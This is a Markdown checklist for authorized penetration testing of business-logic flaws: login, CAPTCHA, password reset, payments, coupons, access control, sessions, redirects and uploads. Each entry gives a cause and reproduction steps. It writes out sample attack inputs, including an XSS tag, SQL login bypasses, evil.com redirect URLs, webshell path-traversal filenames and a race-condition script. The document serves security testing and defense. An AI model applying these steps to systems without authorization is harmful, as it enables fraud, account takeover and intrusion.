# Business Logic Vulnerability Checklist

> Companion to [SKILL.md](./SKILL.md), [SCENARIOS.md](./SCENARIOS.md), [METHODOLOGY.md](./METHODOLOGY.md). Distilled from instructor-led classes and the original `Logic Vulnerabilities Checklist.pdf` curriculum, every entry below has a **why** (root cause) and a **verify** (how to reproduce).

Each checklist entry is organized into three columns: `Item | why | verify`. `why` is the root cause of the vulnerability; `verify` is the minimal set of steps another engineer can follow to reproduce it 1:1.

---

## 0. Compliance Preconditions (first checklist item for every project)

| Item | why | verify |
|---|---|---|
| Written authorization obtained, with clear scope, time window, and reachable data types | Article 22 of the Cybersecurity Law / Article 285 of the Criminal Law require all testing to stay in scope | Check the authorization letter; target system inventory; storage path of the data collection logs |
| Test tools are not "designed specifically for intrusion or illegal control" | The amendment to Article 285 of the Criminal Law prohibits providing dedicated intrusion tools | Tool source (github / vendor), purpose statement, whether it is flagged as malware |
| No real citizen personal data is touched / stored / transmitted during testing | Article 38 of the Cybersecurity Law strictly prohibits illegally obtaining or providing personal information | Real-name / ID card testing **may only use the test identities provided by the authorizing party**; exported files must be masked |
| Integer overflow / resource exhaustion / high-concurrency vulnerabilities are double-confirmed before triggering | They easily take services down and can escalate to the crime of damaging a computer information system | Second written confirmation + schedule during a low-traffic business window |

Reference: 8. Logic Vulnerabilities.pdf page_00001 / page_00002.

---

## 1. Login Module

| Item | why | verify |
|---|---|---|
| Login endpoint rate-limits or blocks on consecutive failures | Otherwise accounts can be enumerated / credential-stuffed | Submit wrong passwords 5–10 times in a row with Burp Intruder; check whether an image CAPTCHA, IP ban, or account lockout triggers |
| CAPTCHA has a time limit (≤ 5 min) and is single-use | Otherwise it can be brute-forced or replayed | Wait for the CAPTCHA to expire before submitting; or submit the same CAPTCHA repeatedly and check whether it is still accepted |
| CAPTCHA is not returned in plaintext in the response | 8. Logic Vulnerabilities.pdf page_00020 case: the JSON `{"randm":9759,"code":0}` hands it over directly | Capture traffic and search the response body for fields such as `code`/`randm`/`captcha` whose value matches the SMS content |
| No "universal CAPTCHA" allowed | `000000`/`123456` left over by developers are easy to abuse | Try common universal codes against login or reset flows |
| Session ID must be reissued after login | Otherwise session fixation is possible | Compare cookies before and after login and check whether SESSIONID changes |
| Cookie / Token carry `HttpOnly` and `Secure` flags and no predictable sequence | Weak tokens can be enumerated or forged | Inspect cookie attributes in DevTools; analyze the token structure for plaintext uid / role |
| No empty-password or bypassable "short-circuit" login | Missing validation allows logging in as anyone | Submit an empty `password=`; submit `username=admin'/*` and similar |
| Error messages give the same vague reply for "user exists / does not exist" | Otherwise users can be enumerated | Enter a known user and a random user; compare response text, status code, and timing |
| Third-party / SSO login callbacks strictly validate that the authorization code is bound to the user ID | A callback that only trusts the passed user_id parameter means account takeover | Change the `uid`/`openid` parameter to the victim's ID in the third-party login callback request and check whether it logs in to the victim's account |
| The `status`/`is_login`/`code` flags in the login response cannot be rewritten on the client to fake a session | The backend never establishes a session and the frontend relies on response fields | Intercept the response, change `success:false` to `true` and `is_login:0` to `1`, and check whether the protected page opens |
| Biometric endpoints must include liveness detection and reject static images / pre-recorded video | Validating only the feature value without liveness allows media substitution | Submit a legitimate user's static face photo / screen recording in place of the camera stream and check whether it is judged as live |
| Hardware key / USB-Key signatures carry a validity window and a one-time nonce | Otherwise old signatures can be replayed and forged keys reused | Intercept one legitimate signed request, replay the old signature or modify the device-id field, and check whether the server rejects it |
| Login/registration `return_url`/`redirect`/`callback` go through a domain allowlist | Otherwise any external site can phish | Change `return_url=https://evil.com` and check whether the response Location points off-site |

Reference: Logic Vulnerabilities Checklist.pdf page_00003, 8. Logic Vulnerabilities.pdf page_00019/00020.

---

## 2. Registration Module

| Item | why | verify |
|---|---|---|
| Backend independently validates the image / SMS CAPTCHA; frontend validation is UX only | Skipping the frontend is equivalent to skipping validation | Intercept the registration request in Burp, delete the `verifycode` parameter, and replay |
| SMS CAPTCHA is strongly bound to the phone number | Without binding, a code sent to A can be used to register B | Capture traffic, set `mobile=A` but `code=B's code`, and check whether it succeeds |
| An email/phone number cannot be registered repeatedly | Missing uniqueness enables account farming and credential stuffing | Register several times with the same email + different usernames; register the same email concurrently |
| Registration endpoint resists brute force (rate limit + image CAPTCHA + device fingerprint) | Otherwise it is used for bulk sock-puppet accounts | Submit a different username every second from a script and check whether it succeeds |
| CAPTCHA / registration tokens are not returned in the response | Returning them bypasses verification | Capture traffic and check whether the response returns `randm`/`activation_token` directly |
| Official accounts / mini programs / internal endpoints enforce the CAPTCHA too | Endpoints "only managed by the official account" are a high-risk spot | Try endpoints not exposed on the H5 page but present inside the App (Logic Vulnerabilities Checklist.pdf page_00004) |
| Username / nickname fields filter XSS | Injecting XSS at registration is the classic stored variant | Enter `<script>alert(1)</script>` at registration, then check the profile page after login |
| Token / timestamp replay cannot bypass duplicate protection | Otherwise bulk re-registration is possible | Change the timestamp on the same registration request and replay |
| Re-registering with the same username/email right after account deletion must not inherit old entitlements, orders, balance, or VIP | The deletion flow does not fully clear associated data / sessions | Delete the account → immediately re-register with the same account and log in; check order / balance / VIP status |
| Risk rules cover the "many similar virtual accounts placing bulk orders" scenario | Risk control that watches a single account or a single feature is bypassed by multiple accounts | Register N accounts with different emails but the same device / IP and run the promo-abuse action concurrently to see whether it is blocked |
| Multi-step registration validates on the backend that prior steps were actually completed | Otherwise an attacker can POST the last step directly and bypass email/phone verification | Run one normal registration and capture all requests; next time send only the "set password" step and check whether it succeeds |

Reference: Logic Vulnerabilities Checklist.pdf page_00004.

---

## 3. Password Recovery

| Item | why | verify |
|---|---|---|
| Reset tokens must not be based on weak randomness | `Windows rand()` max=32768 is enumerable | Check whether the backend generates tokens as `md5(rand())`; brute-force a full 0–32768 dictionary locally and compare (Logic Vulnerabilities Checklist.pdf page_00011) |
| Reset token is single-use + short-lived | Otherwise it can be replayed | After a successful reset, use the same token to change another password and check whether it is still accepted |
| The "target user" in the reset flow is determined by the server-side session and cannot be replaced via the request body | Otherwise changing user_id resets someone else's password | Start your own reset, and at step 4 change `user_id` or `email` in the request body to the victim's and check whether it succeeds |
| CAPTCHA is strongly bound to the submitted phone number | Without binding, "receive the code on your own phone, change the victim's number" completes the reset | Capture traffic, set `phone=victim` and `code=the code you received`, and check whether it passes |
| Old reset tokens are invalidated immediately after an email change | Otherwise "request token → change email → take over with the old token" works | Request a token, immediately change the email, then use the old token and check whether it is still valid |
| The modified link is bound to the current session / device | Otherwise the reset can be hijacked across devices | Request a token in a desktop browser and use it in a mobile browser; check whether it still completes |
| Every step of the recovery flow strongly validates that the previous step actually passed (state machine) | Otherwise the verification step can be skipped and the password changed directly | POST the password-change endpoint directly without the verification-step flag |
| SMS CAPTCHA must not be written into a cookie / response packet | Same class of issue as 8. Logic Vulnerabilities.pdf page_00020 | Capture traffic and search the response body for `"randm"`, `"verify_code"` |
| Reset tokens must not "pretend to be encrypted" with reversible encoding such as Base64 | A simple decode yields the plaintext code | Capture the password reset response, base64/url-decode the suspected fields; plaintext output means a direct reset |
| Cross-step tokens cannot be reused: an email-verification token must not be fed back into the phone-verification step | The backend only checks that the token is valid, not which step it belongs to | Obtain reset_token at step A, skip B/C, pass the token directly at D (set new password), and check whether it succeeds |
| Diff-analyze the packets across the whole recovery flow to find breakpoints | Differences between users / between steps often reveal token generation patterns / missing validation fields | Use Burp Comparer to diff the URL and POST body of several reset requests and check whether timestamp / UID / token are predictable |
| reset_token / CAPTCHA appearing in the URL / HTML source / JS strings is a high-severity finding | Direct exposure on the frontend equals bypassing authentication | grep the page source and JS files for the keywords `token`, `code`, `answer`, `reset_id` |

Reference: Logic Vulnerabilities Checklist.pdf page_00004/00005/00011.

---

## 4. Captcha Module

| Item | why | verify |
|---|---|---|
| Endpoint rate-limits per IP / phone number / device per unit time | Otherwise it is an SMS bombing vector | Send 100 requests for the same phone number in a row with Burp Repeater and check whether every one is still sent |
| Rate limits cannot be bypassed under high concurrency | A simple counter has a race | Fire simultaneously with Burp Turbo Intruder `concurrentConnections=30` and check whether the limit is broken (8. Logic Vulnerabilities.pdf page_00016) |
| "Already sent" state does not rely on Cookie / JSESSIONID | Deleting the cookie resets it | Capture traffic, delete the Cookie, replay, and check whether it succeeds again |
| Phone number field is strictly trimmed + length-validated | `13888888888 ` (trailing space), `+86`, `/r/n` and similar bypass it | Submit `phone=13888888888 `, `phone=8613888888888`, `phone=13888888888\r\n` |
| Overlong phone numbers are rejected instead of being auto-truncated by the gateway | A 12-digit `138888888889` truncated to the first 11 digits is still sent | Capture traffic, submit a 12-digit number, and check whether the SMS is still dispatched |
| CAPTCHA is not echoed in the response | 8. Logic Vulnerabilities.pdf page_00020 | Search the response body for digits matching the SMS |
| The same CAPTCHA cannot be used more than once | Otherwise it can be replayed | Enter the correct code and submit it N times, checking whether it succeeds |
| Sufficient length (6+ digits recommended) resists brute force | A 4-digit number can be brute-forced in 5 minutes | Brute-force 0000–9999 with Burp Intruder and measure the elapsed time |
| No leftover "universal code" exists | 8. Logic Vulnerabilities.pdf page_00008 | Try `000000`, `123456`, `888888`, `111111` |
| Requests with the captcha parameter removed are still rejected | The backend must strictly require the parameter to be present | Remove the `captcha=` parameter in Burp and replay |
| CAPTCHA is bound to the current session / account context and cannot be reused across accounts | Validating only the numeric value without a session binding lets it be borrowed | Request a CAPTCHA for account A and enter A's code in the next step of account B's flow; check whether it passes |
| A CAPTCHA is destroyed immediately after one use; "used but not destroyed, therefore replayable" is not allowed | Missing single-use semantics means replay can complete multiple operations | After one successful validation, submit the same CAPTCHA again and check whether it is still accepted |
| The recipient phone/email parameter cannot be rewritten by the request body to an attacker-controlled address | The send-CAPTCHA endpoint does not verify that the request origin matches the recipient | Intercept the "send CAPTCHA" request, change `phone` / `email` to the attacker's address, send it, and check whether the attacker receives the code |

Reference: 8. Logic Vulnerabilities.pdf page_00014~00023, Logic Vulnerabilities Checklist.pdf page_00007/00008/00009.

---

## 5. Payment and Top-Up

| Item | why | verify |
|---|---|---|
| Server independently validates the amount (does not trust client `amount`/`total_price`) | Classic client-controlled parameter | Capture traffic, change `amount=0.01`/`amount=-100`, and check whether the order takes effect |
| Payment status is written by the backend from the gateway callback and does not accept client `payment_status=paid` | 8. Logic Vulnerabilities.pdf page_00005 | Change `payment_status=paid`, `is_paid=1` and check whether the order is marked complete |
| Quantity field must be a positive integer | `quantity:-1` / `quantity:0.02` both constitute vulnerabilities | `skuQty:0.02` (8. Logic Vulnerabilities.pdf page_00011), `FoodNum:0.01` (page_00012) |
| Quantity field has an upper bound to prevent integer overflow | int32 max+1 = -2147483648 | Submit `quantity=2147483648` and check whether it wraps (8. Logic Vulnerabilities.pdf page_00008) |
| Coupon face value cannot be negative or greater than the item price | `coupon_amount=-100` adds to the total; `coupon_amount > price` yields a 0 yuan order | Capture traffic and modify the coupon field (8. Logic Vulnerabilities.pdf page_00006) |
| Even when the frontend reports "payment failed", the amount in the order details must equal the item price | The order may already exist, and the in-site wallet can then settle it | Modify the coupon, check the order details, and try paying with the wallet (8. Logic Vulnerabilities.pdf page_00006) |
| Payment endpoint names / channels are validated against an allowlist | Otherwise swapping in a non-existent endpoint "succeeds" | Change `payment_method=invalid_chan` and check the response (8. Logic Vulnerabilities.pdf page_00007 0x05) |
| Trial endpoints are fully isolated from purchase endpoints | Otherwise "change the trial URL to purchase" farms free VIP | Change the trailing `4` (trial) in the URL to `3` (purchase) and check whether it still settles at 0 yuan (8. Logic Vulnerabilities.pdf page_00008 0x11) |
| Payee `username`/`account_id` is determined by the server-side session | Otherwise it can be swapped to the victim and charge them | Change `username=victim` and check whether another user's balance is debited (8. Logic Vulnerabilities.pdf page_00008 0x10) |
| Top-up amount precision is not swallowed by rounding | 0.019 yuan debits only 0.01 while the wallet gains 0.02 | Top up 0.019 and check the actual debit versus the wallet change (8. Logic Vulnerabilities.pdf page_00013) |
| Server uses integers (cents) instead of floats | Float rounding is the root cause of precision vulnerabilities | Check whether the amount in the response is `1.99`/`199` |
| Payment callback validates signature + timestamp + source IP (three checks) | Otherwise a fake success notification is accepted | Capture a real callback and resend a locally forged copy |
| Callback endpoint is idempotent | Otherwise replay ships goods repeatedly | Replay the same callback request N times and check order status changes / multiple shipments |
| Cart is locked once payment completes | Otherwise "pay, then add to cart, and get the new item shipped" works | While staying on the payment page, go back, open another tab, add items, complete payment, and see what actually ships |
| Protection against user/order substitution attacks | Payment notifications must be strictly bound to transaction_id per order | Place a large order and a small order at the same time, then use the small payment notification to confirm the large one |
| Concurrent sign-up on multiple devices does not yield the newcomer discount | The server must lock the user state | Enter the newcomer discount payment page on several phones at once and complete them one by one (Logic Vulnerabilities Checklist.pdf page_00012) |
| Time-limited campaigns use server time and do not trust the client timestamp | Otherwise changing time bypasses them | Change the `time` parameter in the request to a time outside the campaign (Logic Vulnerabilities Checklist.pdf page_00013) |
| Critical fields are signed / HMAC'd server-side, with the signature covering **all** amount-affecting parameters | Otherwise unsigned indirect fields (quantity, discount) still take effect when modified | Compare normal vs tampered requests to find unsigned fields (Logic Vulnerabilities Checklist.pdf page_00017) |
| Mobile clients do not hardcode the RSA private key / MD5 secret | Decompilation exposes them and allows forged signatures | Decompile the APK with jadx and search for `md5`, `RSA`, `SecretKey` strings |
| Currency code `currency` is validated together with the amount; switching to a low-exchange-rate currency is not accepted | The backend does not re-convert the rate and debits the raw number | In the same payment request change `currency=CNY` to `currency=JPY/RUB/INR`, keep the amount value unchanged, and check the actual debit |
| "Non-item amount" fields such as shipping fee / handling fee / discount must be validated as positive | `shipping_fee=-500` wipes out the amount due | Intercept the order request and set the shipping / handling / discount fields negative; check whether the order total is reduced |
| Post-order "edit / exchange / pay the difference" endpoints must re-query the current item price | Otherwise a normal order can be created, its SKU changed to a cheap item, and then paid | Create an order → call the edit endpoint to change the item ID to a cheap item → complete payment and check the actual debit |
| All virtual entitlements (points, VIP, services, coupon reuse rights) must be reclaimed together after a refund / cancellation | The business loop is incomplete; entitlements granted before the refund are not revoked | Run the three steps "purchase → use → refund" and check whether the points balance, VIP tier, and coupon status are restored |
| Payee / merchant / withdrawal account fields are determined by the server-side session and cannot be replaced via the request body | An attacker can change receiver_account to route funds into their own account | Intercept the withdrawal / transfer request, change the `receiver_account` / `merchant_id` fields, and see where the funds go |
| One successful payment triggers exactly one shipment / one top-up credit | A "simulated payment success callback" without idempotency can be freeloaded N times | Capture the real successful-payment callback or confirmation request, replay it at high frequency with Burp Repeater, and check whether inventory/balance changes multiple times |
| The system has aggregate risk control for micro-profit promo abuse such as "0.001 yuan profit per call, 1 million calls a day" | The per-call difference is small but the accumulation is huge | Estimate per-call margin + endpoint frequency + daily cap to compute the cumulative profit |

Reference: 8. Logic Vulnerabilities.pdf page_00004 ~ 00013, Logic Vulnerabilities Checklist.pdf page_00002/00012/00013/00017/00018.

---

## 6. Coupons / Points / Gift Cards

| Item | why | verify |
|---|---|---|
| A single coupon is one-time use + its state is bound to the order | Otherwise the coupon survives order cancellation and can be reused | Create an order → cancel → order again and check whether the coupon is still usable (Logic Vulnerabilities Checklist.pdf page_00013) |
| The same coupon cannot be applied to multiple orders concurrently | Race condition | Submit the same coupon application 20 times with Burp Repeater Group "Send in parallel" |
| Coupon value range is strictly validated | Prevents `value=-100`, `value=999999` | Capture traffic and modify the face value |
| Submitting multiple coupons in array form is rejected | `couponid[0]=A&couponid[1]=B` is a common bypass | Change the request to array form (see SCENARIOS.md §6.1) |
| Points redemption value has an upper bound and is ≥0 | Otherwise negative values add points | Change `points=-1000` |
| Invite codes do not form self-loops / infinite chains | Create accounts with throwaway email → invite each other → unlimited commission | Create accounts A, B, C that enter each other's invite codes and check whether commissions are credited |
| Concurrent redemption of a gift card / redemption code is rejected | Classic double-spend scenario | Replay the redemption request in parallel with Burp |
| Lottery draw count / probability cannot be controlled by the client | Same class as 8. Logic Vulnerabilities.pdf page_00009 | Capture traffic and change `chance_count`, `prize_id` |

Reference: Logic Vulnerabilities Checklist.pdf page_00006/00013, SKILL.md §4.

---

## 7. Orders and Cart

| Item | why | verify |
|---|---|---|
| Total amount is recomputed server-side as unit price × quantity; the client `total` is not trusted | Otherwise changing total means paying anything | Capture traffic, modify `total_amount`, and check the actual debit |
| Negative / 0 / fractional quantities are all rejected | 8. Logic Vulnerabilities.pdf page_00011 / 00012 | `quantity=-1`, `quantity=0`, `quantity=0.02` |
| Correct concurrency handling when stock is 0 / near 0 | Prevents overselling | Buy the last remaining item from multiple threads simultaneously |
| The order state machine allows only legal transitions | Otherwise PUT `status=paid`/`refunded`/`shipped` jumps directly | Call the state-change API directly (see SKILL.md §6) |
| No transition from a shipped / completed order back to pending payment | Otherwise "cancel a shipped order to farm refunds" works | Try to set status backwards |
| Order IDs are not enumerable (UUID rather than auto-increment) | Otherwise iteration exposes other users' orders | Increment `order_id=1..N` and check whether other users' order data is returned |
| The order details endpoint performs its own ownership check (not only on the ID) | IDOR | Use A's token to access B's order ID |
| The same order cannot be submitted for payment concurrently | Otherwise double-spend is possible | Submit the same cart_id concurrently and check whether multiple debits occur with only one credit |
| Returns/refunds cannot skip merchant review | 8. Logic Vulnerabilities.pdf page_00009 | Call the refund API directly, bypassing review |
| Receipt confirmation is bound to the real shipping address / user confirmation | Otherwise auto-confirmation can be bypassed | Call the confirm-receipt endpoint directly |

Reference: 8. Logic Vulnerabilities.pdf page_00009, Logic Vulnerabilities Checklist.pdf page_00015/00016.

---

## 8. IDOR / Privilege Escalation / Broken Access Control

| Item | why | verify |
|---|---|---|
| All APIs go through a Filter / middleware for unified authentication (not just hidden entries on the frontend) | Common Java Web defect: only Servlets forward pages without a Filter, so every non-login page is reachable unauthenticated | Delete the Cookie, access `/api/*` directly, and check whether data is still returned |
| Resource IDs must be ownership-checked, not merely "logged in" | Classic horizontal broken access control: the endpoint takes an ID after login without checking ownership | Use account A to access account B's user_id resource |
| Role fields (role/level) are not modifiable in the cookie / request body | base64 cookie `uid=admin1` | Modify the uid / role fields in the cookie and replay |
| RBAC data consistency: after a permission is removed in the UI, no duplicate rows remain in the database sys_menu | Common backend defect: duplicate sys_menu rows mean permission revocation never takes effect | Revoke a user permission and check whether the record is still present in the sys_menu table |
| Cookie substitution cannot reach administrator data | Handing a captured admin Cookie to a normal user grants access — the classic cookie substitution attack | Capture traffic as admin, then replay it with a normal account using the admin Cookie |
| The `/admin/*` path Filter uses `request.getServletPath()` rather than `getRequestURI()` | `getRequestURI` does not normalize the path, so semicolon truncation defeats the check | Try whether `/admin/;/login` bypasses it |
| `..//` in the path cannot truncate the Filter | `/FilterDemo/../../index.jsp` is the classic Servlet defect that truncates past the login check | Submit `/admin/../../home`, `/admin/..%2F..%2F` and inspect the response |
| Admin URLs are not exposed / enumerable | Hitting the admin entry directly (e.g. `main.php`) means unauthenticated access | Try common paths `admin.php`, `/admin`, `/manage` |
| Spring Security antMatchers configuration has full coverage | `.antMatchers("/system/menu/**").hasRole("admin")` matches only the prefix; any omitted endpoint path is left unauthenticated | grep `@PreAuthorize`, `@RequestMapping` and compare against the configuration |
| Every "admin-visible data" endpoint checks the requesting user's role | Prevents vertical broken access control | Call the admin API with a user token |
| Third-party / internal endpoints must be authenticated | Any exposed `/api/internal/*` is unauthenticated access | Probe internal endpoints with nmap / dirsearch |
| Internal assets are not exposed through host collision | 8. Logic Vulnerabilities.pdf, 2022 section 20: `host_scan.py` uncovers injection / upload / broken access control | `python3 host_scan.py -d target.com -t 100` |
| Email / phone change endpoints must first verify the old bound credential (old password / old email code / old phone code) | Skipping the original check and sending `new_email=attacker` takes over the account | Intercept the "change email/phone" request, remove the old-credential field or leave it empty, and check whether the change is still allowed |
| UID is validated for consistency with the session token: a token belonging to A with uid=B in the body is rejected | A backend that only reads uid and ignores token ownership has horizontal broken access control | Keep A's Cookie/Token unchanged, change `uid` in the request body to B, and check whether B's data is returned |
| Permission policy is consistent across entry points (Web, App, mini program, public API) | Web blocks it / App does not = alternative-entry bypass | Test the same restricted function on each client and compare whether the permission checks match |
| Group / social management actions (kick, mute, pin) validate server-side that "the operator's identity relates to the target object" | Otherwise target_uid can be changed to affect non-members or the group owner | Intercept the kick request, change `target_uid` to the group owner or a non-member ID, and check whether it executes |
| Upgrading/downgrading entitlements fully switches old and new role permissions with no residual RBAC data | Role-update logic that only inserts and never deletes causes permission pollution | Demote a user from admin to user, immediately call admin APIs, and check whether they still work |
| Hidden share-link IDs / gift IDs / campaign IDs must be randomized or carry an access ACL | Sequential numbers allow iterating other people's private itineraries or resources | Take one legitimate ID and enumerate nearby IDs with Intruder to check whether other users' data is returned |

Reference: common authentication defect patterns in Java Web Filter / Spring Security (details can be expanded in SCENARIOS.md).

---

## 9. Real-Name Verification and Privacy Compliance

| Item | why | verify |
|---|---|---|
| Verification status locks after real-name authentication; "deliberately submit wrong data, get rejected, then edit" must not work | 8. Logic Vulnerabilities.pdf page_00029: deliberately submit a wrong ID number → rejection → reset entry | Submit verification with a wrong ID number; after rejection, check whether the identity details can still be changed |
| Submitting a wrong ID number N times triggers automatic lockout or manual review | Otherwise replay bypasses the anti-addiction system | Submit five different wrong ID numbers in a row and check whether risk control triggers |
| The server must not trust the client-supplied success field | 8. Logic Vulnerabilities.pdf page_00022/00023: changing `success:true` bypasses password validation and rebinds the phone number | Change the response `success:false → true` in Burp and check whether the frontend flow proceeds |
| Changing the phone number / email requires verifying the old credential first (password or old phone code) | Missing validation means direct takeover | POST the change endpoint directly without the verification field |
| Profile fields cannot be used to modify another user's data without authorization | Changing user_id edits someone else's profile | Capture traffic, change `user_id=victim`, and check whether it succeeds |
| Avatar / file upload has strict type validation + sandboxing | Prevents webshell + XXE | Upload `.php`/`.jsp`, upload a docx containing `<!ENTITY>` |
| Data masking is consistent across endpoints | 8. Logic Vulnerabilities.pdf case: A shows `138****5678`, B shows `1384***5678`, C shows `13845**678`; combining them restores the number | List every endpoint leaking the same field and compare the masking schemes |
| Sensitive fields are not returned in full in responses | User-info queries return the full password / id_card | Capture login / profile query responses and search for `password` and ID card fields |
| Endpoint enumeration has rate limits + behavior analysis | Prevents ID-number brute force (8. Logic Vulnerabilities.pdf page_00027: different status codes 501/531 leak validity) | Enumerate with incrementing ID numbers in Burp and compare response differences (length/code) |

Reference: 8. Logic Vulnerabilities.pdf page_00022/00023/00027/00028/00029/00030.

---

## 10. VIP / Subscription / Resource Access / Paid Content

| Item | why | verify |
|---|---|---|
| Resource links (video/audio/course files) must be authenticated server-side; no direct links in the response | 8. Logic Vulnerabilities.pdf page_00031/00032/00033: traffic capture reveals `previewPullUrl: ...flv` direct downloads of VIP resources | Capture the details endpoint response and search for `.flv`, `.mp4`, `.m3u8`, `url`; paste into VLC or a flv.js demo to play |
| Swapping a free course ID for a paid course ID cannot bypass the paywall check | Classic IDOR scenario | Capture the free course endpoint, replace the ID with the paid course ID, and check whether the content is still returned |
| Direct links carry a short-lived signature + Referer + IP checks | A merely public link can still be shared | Copy the link into an environment without a Referer (curl) and check whether the download works |
| VIP duration upgrades are idempotent and duplicate-protected | Concurrent pay-the-difference upgrades across clients are locked (Logic Vulnerabilities Checklist.pdf page_00012) | Click "pay the difference to upgrade" on several devices at once, complete payment, and check whether the VIP duration stacks multiple times |
| The trial → purchase flow is isolated | Changing the endpoint number on the trial endpoint grants a purchase (8. Logic Vulnerabilities.pdf page_00008) | Change the URL's trailing `/4` to `/3` and check whether the trial price still applies |
| Premium APIs are rejected immediately after a membership downgrade | Hiding it in the UI ≠ rejecting it on the backend | Call the premium endpoint successfully after upgrading, then call it immediately after downgrading and check whether it still returns 200 |
| VIP tier field cannot be changed in the request body | `vip_level=99` in the cookie or request body | Capture traffic and modify the corresponding field |

Reference: 8. Logic Vulnerabilities.pdf page_00031~00033, Logic Vulnerabilities Checklist.pdf page_00012.

---

## 11. URL Redirect / SSO / Third-Party Systems

| Item | why | verify |
|---|---|---|
| Redirect parameters go through an allowlist or accept only a path | Otherwise arbitrary-URL redirect phishing is possible | `?url=https://evil.com` and check whether it redirects |
| Validation must cover encoding bypasses | `?`, `@`, `/`, `#`, subdomains, malformed URLs, direct IP access and other tricks (Logic Vulnerabilities Checklist.pdf page_00015) | Submit `https://target.com@evil.com`, `https://target.com.evil.com`, `https://evil.com/?target.com`, `https://evil.com#target.com`, `https://[::1]/`, `https://0x7f000001/` |
| The OAuth callback address is bound to the client rather than to user input | Otherwise any callback can obtain the token | Change `redirect_uri=evil.com` and check whether the token is issued |
| Webhook callbacks validate signature + timestamp + IP allowlist | Otherwise payment/subscription events can be forged | Forge a callback locally and POST it directly to `/webhook/*` |
| Third-party account endpoints are unauthenticated | Logic Vulnerabilities Checklist.pdf page_00007: unauthenticated third-party system | Delete the cookie and access /third/api/* |
| Third-party application versions have no known CVEs | Outdated components | Check the version with wappalyzer / banner grab |

Reference: Logic Vulnerabilities Checklist.pdf page_00007/00014/00015.

---

## 12. Cookie / Token / Session

| Item | why | verify |
|---|---|---|
| Cookies set with `HttpOnly`, `Secure`, `SameSite=Lax+` | Prevents XSS cookie theft | Check Cookie attributes in DevTools |
| Tokens are unpredictable / non-enumerable (≥128-bit randomness recommended) | Weak randomness is enumerable | Collect several tokens and compare for patterns (increment / timestamp + short salt) |
| Tokens have a reasonable expiry + single-device / single-client binding | Otherwise one theft grants permanent control | Try the same token 7 days after login, or log in on multiple clients and check whether they kick each other out |
| All old tokens are invalidated immediately after a password change | Otherwise changing the password is meaningless | Log in on device A, change the password on device B, and check whether A is kicked out |
| Cookies do not carry business-critical state fields | Do not write `is_paid=1` into a cookie | Capture the cookie and check whether it contains `role`/`is_paid`/`vip` |
| Modifying cookie fields cannot affect permissions | Same class of issue as 8. Logic Vulnerabilities.pdf page_00017 | Modify `JSESSIONID`, `uid` and check the response changes |
| Resetting the cookie does not reset the server-side CAPTCHA counter | Otherwise deleting the cookie lifts the block | Delete the cookie, request a new CAPTCHA, and check whether it succeeds again (8. Logic Vulnerabilities.pdf page_00017) |
| Tokens are not generated from client-controllable data (username + timestamp) with a weak algorithm | Patterns like `md5(username+timestamp)` are classic forgery points | Capture tokens for several accounts/times, generate them locally with the same algorithm, swap them in, and check whether protected resources are accessible |
| Old tokens are globally invalidated within 5 seconds after logout / password change / rebinding | Otherwise invalidated credentials can still call sensitive endpoints | Old device sends a request → new device logs out → old device sends again, and check whether it is rejected |
| One-time tokens / nonces / CSRF tokens are void immediately after the first successful use | Without voiding, sensitive operations can be replayed | Capture a request containing a one-time token, submit it twice, and check whether the second is rejected |
| Cross-device / cross-IP token use triggers risk control (anomalous-login alert or forced re-authentication) | Without context binding a stolen token works anywhere | Log in on device A to obtain the Token, then call sensitive APIs from device B / a different IP / a different UA with the same token and check whether it is rejected |

Reference: Logic Vulnerabilities Checklist.pdf page_00011, SCENARIOS.md §5.3.

---

## 13. Race Condition / Concurrency (cross-cutting)

> For every attack above marked as a "single success", ask again: **can concurrency break through?**

| Scenario | Test method |
|------|--------|
| Coupon single-use | Apply 20 times simultaneously with Repeater Group `Send in parallel` |
| Gift card balance deduction | Turbo Intruder concurrentConnections=30 |
| Purchase limit "one per person" | Claim simultaneously from multiple accounts / multiple IPs |
| Rate-limited SMS CAPTCHA | 8. Logic Vulnerabilities.pdf page_00016 case: concurrentConnections=30, requestsPerConnection=10 |
| Multi-client concurrent membership upgrade | Logic Vulnerabilities Checklist.pdf page_00012 |
| Concurrent registration with the same email | Expect the "uniqueness constraint" to hold; otherwise two accounts |
| Concurrent checkout on the same cart | Double spend |

Reference script:

```python
# Burp Turbo Intruder template
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=10,
                           pipeline=False)
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate='race1')
    engine.openGate('race1')
```

---

## 14. Comments and Third-Party Inputs

| Item | why | verify |
|---|---|---|
| Comment fields use parameterized SQL + XSS filtering | POST/Cookie injection + comment XSS | Submit `'`, `<script>` |
| Comments require token / session validation against CSRF | Otherwise comments can be forged | Submit after removing referer / token |
| Comment user IDs cannot be iterated to obtain user info | IDOR | Change `userid=N` and check for leakage |
| Comment rate limiting + risk control | Prevents comment spam | Submit at high frequency and check whether it is blocked |

Reference: Logic Vulnerabilities Checklist.pdf page_00007.

---

## 16. File Upload Business Logic

> Covers only the logic validation of the "upload business" itself. For generic exploit chains such as webshell / parser vulnerabilities / sensitive file reads, also load `upload-insecure-files/SKILL.md`.

| Item | why | verify |
|---|---|---|
| Uploads are validated by file signature / magic bytes, not by `Content-Type` and extension | Checking only MIME / extension is bypassed by packet tampering | Intercept the upload request, set `Content-Type` to `image/jpeg` with PHP content in the body, and check whether the upload succeeds and executes when parsed |
| Extension validation rejects double extensions, mixed case, trailing dot, `;` truncation, and null bytes | `.php.jpg`, `.Php`, `.php.`, `.php;.jpg`, `.php\x00.jpg` are all common bypasses | Fire one shot each with `shell.php.jpg` / `shell.Php` / `shell.php%00.jpg` / `shell.php;a=1` |
| Filenames are normalized; `..` / absolute paths / control characters are rejected | `filename=../../webshell.php` writes to the root directory | Intercept the upload request, change `filename` to `../../webshell.php`, and check the drop path |
| The upload drop path cannot be controlled by client fields | Otherwise files at arbitrary paths can be overwritten | Capture traffic and check whether the request contains `path` / `dir` / `category` fields; try setting them outside the business directory |
| Upload storage paths are not enumerable and cannot be overwritten across users | `/uploads/UID/filename` is reachable once the UID is known | Upload `a.png` as A, then upload the same filename as B and check whether A's file is overwritten or written into A's path |
| Server-side image parsing / conversion runs in a sandbox with pinned versions | ImageMagick / FFmpeg / Pillow all have an RCE history | Upload a JPG with malicious EXIF / payload to trigger a known CVE and observe the server's reaction |
